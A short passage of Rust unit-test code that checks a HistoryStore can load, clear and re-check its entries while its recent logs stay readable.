    let store = HistoryStore::new(paths);
    assert!(!store.load_entries().is_empty());
    store.clear_entries().unwrap();
    assert!(store.load_entries().is_empty());
    assert!(!store.read_recent_logs(10).is_empty());
}


